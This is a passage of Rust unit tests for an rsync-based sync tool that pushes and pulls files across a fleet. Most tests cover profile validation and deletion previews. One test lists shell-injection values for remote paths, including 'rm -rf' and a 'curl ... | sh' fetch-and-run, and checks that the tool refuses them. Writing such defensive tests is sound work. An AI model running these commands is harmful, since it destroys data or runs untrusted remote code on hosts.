    let transfer = plain.transfer("push-code", "edge", "edge", false).unwrap();
    assert!(!transfer.argv.iter().any(|a| a.starts_with("--delete")));
}

/// A fleet-wide pull that deletes into one shared directory is refused.
///
/// Each host in turn would remove everything the previous ones fetched, so
/// the profile ends having collected one host's files and destroyed the
/// rest. There is no reading of that configuration under which it is what
/// someone meant.
#[test]
fn deleting_into_a_path_every_host_shares_is_refused_rather_than_run() {
    let shared: SyncProfile = toml::from_str(
        r#"
direction = "pull"
from = "@work:~/logs"
into = "~/fleet/logs"
delete = true
"#,
    )
    .unwrap();
    assert!(matches!(
        shared.validate("pull-logs"),
        Err(SyncError::DeleteIntoSharedPath { .. })
    ));

    let scoped: SyncProfile = toml::from_str(
        r#"
direction = "pull"
from = "@work:~/logs"
into = "~/fleet/logs/{host}"
delete = true
"#,
    )
    .unwrap();
    assert!(scoped.validate("pull-logs").is_ok());
}

#[test]
fn user_excludes_come_before_includes_so_they_win() {
    let profile: SyncProfile = toml::from_str(
        r#"
direction = "pull"
from = "@work:~/logs"
into = "~/l/{host}"
include = ["*.json"]
exclude = ["secret/"]
"#,
    )
    .unwrap();
    let transfer = profile.transfer("p", "edge", "edge", false).unwrap();
    let exclude = transfer
        .argv
        .iter()
        .position(|a| a == "--exclude=secret/")
        .unwrap();
    let include = transfer
        .argv
        .iter()
        .position(|a| a == "--include=*.json")
        .unwrap();
    assert!(exclude < include, "rsync takes the first matching rule");
}

#[test]
fn a_dry_run_says_so_to_rsync_as_well() {
    let transfer = push().transfer("push-code", "s1", "s1", true).unwrap();
    assert!(transfer.argv.contains(&"--dry-run".to_owned()));
}

#[test]
fn the_host_set_comes_from_the_remote_endpoint() {
    assert_eq!(push().host_set("p").unwrap(), "@queues");
    assert_eq!(pull().host_set("p").unwrap(), "@work");
}

#[test]
fn a_path_containing_a_colon_still_parses() {
    let profile: SyncProfile = toml::from_str(
        r#"
direction = "push"
sources = ["a"]
to = "edge:~/runs/2026-01-01T00:00:00"
"#,
    )
    .unwrap();
    // Split on the first colon: a host-set expression has none, a path may
    // have several, and a timestamped run directory always does.
    assert_eq!(profile.host_set("p").unwrap(), "edge");
    let transfer = profile.transfer("p", "edge", "edge", false).unwrap();
    assert_eq!(
        transfer.argv.last().unwrap(),
        "edge:~/runs/2026-01-01T00:00:00"
    );
}

#[test]
fn missing_transfer_paths_name_the_required_field() {
    for (field, profile) in [
        ("sources", "direction = 'push'\nto = '@queues:~/ws'"),
        ("into", "direction = 'pull'\nfrom = '@work:~/logs'"),
    ] {
        let error = validate_profile_text(profile).unwrap_err();
        assert!(
            matches!(error, SyncError::Incomplete { missing, .. } if missing == field),
            "{field}: {error}"
        );
    }
}

#[test]
fn a_verify_hook_on_a_push_is_refused_rather_than_quietly_skipped() {
    // The hook runs as a local process in the destination directory, and a
    // push's destination is on another machine — so `execute` skipped it,
    // and `ok()` treats a skipped verification as a passed one. The profile
    // reported every transfer verified while verifying nothing, which is
    // the shape of failure this whole layer exists to avoid.
    let profile: SyncProfile = toml::from_str(
        r#"
direction = "push"
sources = ["~/ws/"]
to = "@queues:~/ws"
verify = ["sha256sum", "-c", "manifest.txt"]
"#,
    )
    .unwrap();
    assert!(matches!(
        profile.validate("p"),
        Err(SyncError::VerifyOnPush { .. })
    ));

    // The same hook on a pull is exactly what the key is for.
    let profile: SyncProfile = toml::from_str(
        r#"
direction = "pull"
from = "@queues:~/runs"
into = "~/fleet/{host}"
verify = ["sha256sum", "-c", "manifest.txt"]
"#,
    )
    .unwrap();
    assert!(profile.validate("p").is_ok());
}

#[test]
fn a_mistyped_variable_in_into_is_named_rather_than_left_literal() {
    let profile: SyncProfile = toml::from_str(
        r#"
direction = "pull"
from = "@work:~/logs"
into = "~/fleet/{hostname}"
"#,
    )
    .unwrap();
    let error = profile.validate("p").unwrap_err();
    assert!(error.to_string().contains("hostname"), "{error}");
}

#[test]
fn an_endpoint_without_a_colon_is_refused() {
    assert!(matches!(
        validate_profile_text(
            r#"
direction = "push"
sources = ["a"]
to = "@queues"
"#,
        ),
        Err(SyncError::MalformedEndpoint { .. })
    ));
}

#[test]
fn an_unknown_profile_name_lists_the_ones_that_exist() {
    let mut profiles = BTreeMap::new();
    profiles.insert("push-code".to_owned(), push());
    profiles.insert("pull-logs".to_owned(), pull());
    let error = super::lookup(&profiles, "pull-log").unwrap_err();
    // Sorted, not insertion-ordered: a `BTreeMap` holds the profiles, and
    // an alphabetical list is what a human scans for their typo anyway.
    assert!(
        error.to_string().contains("pull-logs, push-code"),
        "{error}"
    );
}

#[test]
fn a_misspelled_profile_key_is_refused_rather_than_ignored() {
    let result: Result<SyncProfile, _> = toml::from_str(
        r#"
direction = "push"
sources = ["a"]
to = "edge:~/ws"
excludes = ["x"]
"#,
    );
    assert!(result.is_err(), "a silently ignored exclude ships secrets");
}
#[test]
fn a_one_off_copy_builds_the_argv_the_written_profile_would_have() {
    // The claim the design makes is that `copy` is the same transfer as a profile
    // and not a second implementation of one. The way to check that is to
    // write the profile and compare argv.
    let written: SyncProfile = toml::from_str(
        r#"
direction = "push"
sources = ["~/models/policy.safetensors"]
to = "@queues:~/models"
"#,
    )
    .unwrap();
    let one_off = SyncProfile::copy(
        "@queues",
        vec!["~/models/policy.safetensors".to_owned()],
        "~/models",
    );
    assert_eq!(one_off, written);
    assert_eq!(
        one_off.transfer("copy", "queue1", "queue1", false).unwrap(),
        written
            .transfer("push-model", "queue1", "queue1", false)
            .unwrap()
    );
}

#[test]
fn a_fetch_with_host_in_the_destination_lands_each_host_somewhere_of_its_own() {
    let one_off = SyncProfile::fetch("@work", "~/runs", "~/fleet/runs/{host}");
    one_off.check_one_destination_per_host(3).unwrap();
    let first = one_off.transfer("fetch", "edge", "edge", false).unwrap();
    let second = one_off
        .transfer("fetch", "ghost1", "ghost1", false)
        .unwrap();
    assert!(first.destination.ends_with("/fleet/runs/edge"));
    assert!(second.destination.ends_with("/fleet/runs/ghost1"));
    assert_ne!(first.destination, second.destination);
    assert!(!first.destination_is_remote);
}

#[test]
fn a_fetch_from_several_hosts_into_one_directory_is_refused_by_name() {
    let one_off = SyncProfile::fetch("@work", "~/runs", "~/fleet/runs");
    // One host is not a collision, so it is allowed: `fetch edge ~/runs
    // ~/here` is the ordinary use.
    one_off.check_one_destination_per_host(1).unwrap();
    let error = one_off.check_one_destination_per_host(4).unwrap_err();
    assert!(
        matches!(error, SyncError::FetchIntoSharedPath { hosts: 4, .. }),
        "{error}"
    );
    // Named, so the reader knows which flag to reach for.
    assert!(error.to_string().contains("{host}"), "{error}");
}

#[test]
fn a_remote_path_that_would_run_a_command_is_refused() {
    // rsync hands a remote path to a shell on the far side — that is how
    // `~` expands — so a path is a command unless something says otherwise.
    for path in [
        "~/ws; rm -rf ~/data",
        "~/ws/$(id)",
        "~/ws/`id`",
        "~/ws && curl http://example.invalid | sh",
        "~/ws\nrm -rf /",
    ] {
        let profile: SyncProfile = toml::from_str(&format!(
            "direction = \"push\"\nsources = [\"~/code\"]\nto = \"@work:{}\"\n",
            path.replace('\n', "\\n")
        ))
        .unwrap();
        assert!(
            matches!(
                profile.transfer("p", "nova", "nova.example", true),
                Err(SyncError::UnsafeRemotePath { .. })
            ),
            "{path} was accepted"
        );
    }
}

#[test]
fn inventory_free_validation_is_structural_but_remote_transfer_stays_restricted() {
    let profile: SyncProfile = toml::from_str(
        r#"
direction = "push"
sources = ["/tmp/source"]
to = "@all:/tmp/a$b"
"#,
    )
    .unwrap();

    // Backend selection has not happened yet, so validation must not apply
    // an SSH shell rule to a path that may be a literal local argv value.
    profile.validate("mixed").unwrap();
    assert!(matches!(
        profile.transfer("mixed", "remote", "remote.example", true),
        Err(SyncError::UnsafeRemotePath { character: '$', .. })
    ));
}

#[test]
fn a_remote_path_rsync_would_send_to_a_daemon_is_refused() {
    // `@h::module` splits into the host set `@h` and the path `:module`,
    // and `addr` + `:` + `:module` is rsync's daemon syntax: a TCP
    // connection to port 873, not a path over SSH.
    for profile in [
        "direction = \"push\"\nsources = [\"~/code\"]\nto = \"@h::module\"\n",
        "direction = \"pull\"\nfrom = \"@h::module/logs\"\ninto = \"~/fleet/{host}\"\n",
    ] {
        let profile: SyncProfile = toml::from_str(profile).unwrap();
        for addr in ["nova.example", "fe80::1"] {
            let refused = profile.transfer("daemon", "nova", addr, true);
            assert!(
                matches!(
                    refused,
                    Err(SyncError::UnsafeRemotePath { character: ':', ref path, .. })
                        if path.starts_with(':')
                ),
                "{refused:?}"
            );
        }
    }

    // A colon after the first character stays a path: timestamped run
    // directories are the reason the endpoint splits on the first colon.
    let timestamped: SyncProfile = toml::from_str(
            "direction = \"pull\"\nfrom = \"@h:~/runs/2026-01-01T00:00:00\"\ninto = \"~/fleet/{host}\"\n",
        )
        .unwrap();
    assert!(
        timestamped
            .transfer("ts", "nova", "nova.example", true)
            .is_ok()
    );
}

#[test]
fn rsync_args_cannot_supply_an_option_terminator_but_keep_other_tokens() {
    let mut profile = push();
    profile.rsync_args = vec!["--rsh".to_owned(), "ssh -o BatchMode=yes".to_owned()];
    let transfer = profile.transfer("push", "h1", "h1.example", false).unwrap();
    let separator = transfer
        .argv
        .iter()
        .rposition(|argument| argument == "--")
        .unwrap();
    assert_eq!(
        &transfer.argv[separator - 2..separator],
        ["--rsh", "ssh -o BatchMode=yes"]
    );

    profile.rsync_args.push("--".to_owned());
    let error = profile.validate("push").unwrap_err();
    assert!(matches!(
        error,
        SyncError::RsyncArgsOptionTerminator { ref name } if name == "push"
    ));
    assert_eq!(
        error.to_string(),
        "sync profile \"push\": rsync_args cannot contain the standalone option terminator --"
    );
}

#[test]
fn a_remote_path_keeps_the_expansions_profiles_actually_use() {
    // `~` and globs stay: every documented profile uses the first, and
    // refusing the second would be a behaviour change with no defence
    // behind it. `-s`/`--protect-args` would have taken both away.
    for path in ["~/ws", "~/ws/logs/*.json", "/scratch/data", "~/ws/run[1-5]"] {
        let profile: SyncProfile = toml::from_str(&format!(
            "direction = \"pull\"\nfrom = \"@work:{path}\"\ninto = \"~/fleet/{{host}}\"\n"
        ))
        .unwrap();
        assert!(
            profile.transfer("p", "nova", "nova.example", true).is_ok(),
            "{path} was refused"
        );
    }
}

#[cfg(feature = "system")]
fn previewed(exit: i32, stdout: &str, truncated: bool) -> super::DeletionPreview {
    TransferOutcome {
        host: "relay01".to_owned(),
        exit,
        stdout: stdout.to_owned(),
        stderr: String::new(),
        verify_exit: None,
        truncated,
    }
    .deletion_preview()
}

/// The preview is the `*deleting` lines and nothing else, and it is exact
/// only when rsync's own count agrees with it.
#[cfg(feature = "system")]
#[test]
fn a_preview_lists_what_rsync_would_delete_and_checks_it_against_the_count() {
    let listed = "*deleting   old/stale.txt\n*deleting   old/\n*deleting    leading space\n\
                  >f+++++++++ new.txt\n.d..t...... ./\n\n\
                  Number of files: 4 (reg: 3, dir: 1)\n\
                  Number of deleted files: 3 (reg: 2, dir: 1)\n\
                  Number of regular files transferred: 1\n";
    let preview = previewed(0, listed, false);
    assert_eq!(
        preview.deletions,
        ["old/stale.txt", "old/", " leading space"]
    );
    assert!(preview.exact);

    let none = previewed(0, "Number of deleted files: 0\n", false);
    assert!(none.deletions.is_empty());
    assert!(none.exact);

    // A count rsync prints with a thousands separator still agrees.
    let mut many = "*deleting   f\n".repeat(1234);
    many.push_str("Number of deleted files: 1,234 (reg: 1,234)\n");
    assert!(previewed(0, &many, false).exact);
}

/// A list that may be short is never called exact: that is the failure the
/// preview exists to prevent.
#[cfg(feature = "system")]
#[test]
fn a_preview_that_may_be_incomplete_is_not_exact() {
    let agreed = "*deleting   a\nNumber of deleted files: 1 (reg: 1)\n";
    assert!(previewed(0, agreed, false).exact);
    // rsync failed, or its output was shortened.
    assert!(!previewed(23, agreed, false).exact);
    assert!(!previewed(0, agreed, true).exact);
    // `--quiet` in the profile's own options: no list and no count.
    assert!(!previewed(0, "", false).exact);
    // The list was hidden but the count was not, and the reverse.
    assert!(!previewed(0, "Number of deleted files: 2 (reg: 2)\n", false).exact);
    assert!(!previewed(0, "*deleting   a\nNumber of deleted files: 0\n", false).exact);
    assert!(!previewed(0, "*deleting   a\nNumber of deleted files: many\n", false).exact);
}

/// The preview's transfer is the dry run, with the list format after the
/// profile's own options so that theirs cannot replace it.
#[test]
fn a_preview_transfer_is_a_dry_run_whose_list_format_comes_last() {
    let profile: SyncProfile = toml::from_str(
        r#"
direction = "push"
sources = ["/tmp/source/"]
to = "@work:/tmp/destination/"
rsync_args = ["--out-format=%n", "--delete-excluded"]
"#,
    )
    .unwrap();
    let host = Host {
        name: "relay01".to_owned(),
        addr: "relay01.invalid".to_owned(),
        local: false,
        peer_addr: None,
        tags: Vec::new(),
        gpus: 0,
        slots: 1,
        slots_explicit: false,
        strict_gpu: false,
        strict_runner: false,
        path: None,
        state_root: None,
        mac: None,
        reserve: None,
        window: None,
        identity: None,
    };
    let preview = profile.preview_for_host("p", &host).unwrap();
    let planned = profile.transfer_for_host("p", &host, true).unwrap();
    let separator = preview.argv.iter().position(|arg| arg == "--").unwrap();
    assert_eq!(preview.argv[separator - 1], "--out-format=%i %n%L");
    assert!(preview.argv.contains(&"--dry-run".to_owned()));
    let mut without = preview.argv;
    without.remove(separator - 1);
    assert_eq!(without, planned.argv, "otherwise the argv `--plan` prints");
}

/// A transfer whose stand-in for `rsync` runs `body` and pulls into the
/// existing local directory `destination`.
#[cfg(feature = "system")]
fn shell_pull(destination: &Path, body: &str) -> Transfer {
    Transfer {
        host: "edge".to_owned(),
        argv: vec!["/bin/sh".to_owned(), "-c".to_owned(), body.to_owned()],
        destination: destination.display().to_string(),
        destination_is_remote: false,
        mkpath: false,
        local: None,
    }
}

/// Serial transfers share the aggregate output ceiling by the number of
/// live streams: two per transfer, four while a verify hook runs too.
#[cfg(feature = "system")]
#[tokio::test]
async fn serial_transfers_share_the_output_ceiling_by_their_live_streams() {
    const TRANSFERS: usize = 16;
    let dir = scratch("serial-share");
    // One destination for every transfer, so they must run one by one.
    let transfers = vec![shell_pull(&dir, "head -c 3000000 /dev/zero"); TRANSFERS];
    assert!(!super::can_run_concurrently(&transfers));
    let verify = stub_rsync(0, false);
    for (hook, streams) in [(&[][..], 2), (&verify[..], 4)] {
        let outcomes = super::execute_all(&transfers, hook, 4).await.unwrap();
        let share = contract::AGGREGATE_OUTPUT_CEILING_BYTES / TRANSFERS / streams;
        let kept: Vec<usize> = outcomes.iter().map(|o| o.stdout.len()).collect();
        assert_eq!(
            kept,
            vec![share; TRANSFERS],
            "{streams} streams per transfer"
        );
        assert!(outcomes.iter().all(|o| o.truncated));
    }
    fs::remove_dir_all(&dir).ok();
}

/// A verify hook ended by a signal has no exit code and is recorded as -1,
/// which no real exit status can be.
#[cfg(feature = "system")]
#[tokio::test]
async fn a_verify_hook_killed_by_a_signal_is_recorded_as_minus_one() {
    let dir = scratch("verify-signal");
    let transfer = shell_pull(&dir, "exit 0");
    let verify = vec![
        "/bin/sh".to_owned(),
        "-c".to_owned(),
        "kill -KILL $$".to_owned(),
    ];
    let outcome = super::execute(&transfer, &verify).await.unwrap();
    assert_eq!((outcome.exit, outcome.verify_exit), (0, Some(-1)));
    assert!(!outcome.ok());
    fs::remove_dir_all(&dir).ok();
}

/// Output the verify hook could not keep marks the outcome truncated even
/// when the transfer's own output was complete.
#[cfg(feature = "system")]
#[tokio::test]
async fn a_truncated_verify_hook_marks_a_complete_transfer_truncated() {
    let dir = scratch("verify-truncated");
    let transfer = shell_pull(&dir, "printf done");
    let verify = vec![
        "/bin/sh".to_owned(),
        "-c".to_owned(),
        "head -c 9000000 /dev/zero".to_owned(),
    ];
    let quiet = super::execute(&transfer, &[]).await.unwrap();
    assert_eq!((quiet.stdout.as_str(), quiet.truncated), ("done", false));
    let verified = super::execute(&transfer, &verify).await.unwrap();
    assert_eq!(verified.stdout, "done");
    assert_eq!((verified.verify_exit, verified.truncated), (Some(0), true));
    fs::remove_dir_all(&dir).ok();
}
